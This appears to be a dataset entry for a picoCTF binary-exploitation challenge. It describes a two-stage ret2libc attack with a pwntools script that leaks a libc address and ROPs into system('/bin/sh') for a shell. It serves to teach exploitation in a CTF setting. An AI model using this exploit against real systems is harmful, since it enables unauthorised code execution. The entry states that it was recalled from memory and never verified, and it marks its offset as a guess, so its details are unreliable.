---
challenge: "Here's a LIBC"
ctf: "picoCTF 2020 Mini-Competition"
year: 2020
category: pwn
difficulty: hard
points: 350
techniques: [stack-buffer-overflow, ret2libc]
tools: [pwntools, gdb, "libc-database", "ROPgadget"]
tags: [binary-exploitation, rop, aslr, ret2libc]
source_url: "https://play.picoctf.org/practice"
license: "unknown"
scrape_date: "2026-12-09"
has_runnable_env: true
flag_format: "picoCTF{...}"
verified: false
status: seed
train_ok: true
---

> [!warning] Unverified (hand-converted from recall)
> Recalled from memory to seed the schema, not re-checked against the source. The flag, exact points, year, source URL, and license may be wrong. Verify before relying on this entry.

## Challenge description

A 64-bit binary with a stack overflow, NX enabled, and a provided libc. No win
function — you must pop a shell via return-to-libc.

## Recon

Given binary + the exact libc. Overflow present; need a leak because of ASLR.

## Key idea

Two-stage [[ret2libc]]: leak a libc address via `puts(puts@got)`, return to
`main` to loop, compute libc base from the provided libc's offsets, then ROP
into `system("/bin/sh")`.

## Solution steps

1. Stage 1: `pop rdi; ret` -> `puts@got` -> `puts@plt` -> back to `main`.
2. Compute `libc_base = leaked_puts - libc.symbols['puts']` using the given libc.
3. Stage 2: `ret` (align) -> `pop rdi; ret` -> `&"/bin/sh"` -> `system`.

## Solve script

```python
from pwn import *
elf = ELF("./vuln"); libc = ELF("./libc.so.6")
rop = ROP(elf); pop_rdi = rop.find_gadget(["pop rdi","ret"])[0]
off = 136                                   # (guess: find with cyclic)
io = remote("HOST", 1234)
io.sendlineafter(b">", flat({off:[pop_rdi, elf.got['puts'], elf.plt['puts'], elf.symbols['main']]}))
leak = u64(io.recvline().strip().ljust(8, b"\x00"))
base = leak - libc.symbols['puts']
binsh = base + next(libc.search(b"/bin/sh")); system = base + libc.symbols['system']
ret = pop_rdi + 1
io.sendlineafter(b">", flat({off:[ret, pop_rdi, binsh, system]}))
io.interactive()
```

## Flag

```
picoCTF{...}   # (unverified)
```

## Source

- Source: picoCTF practice
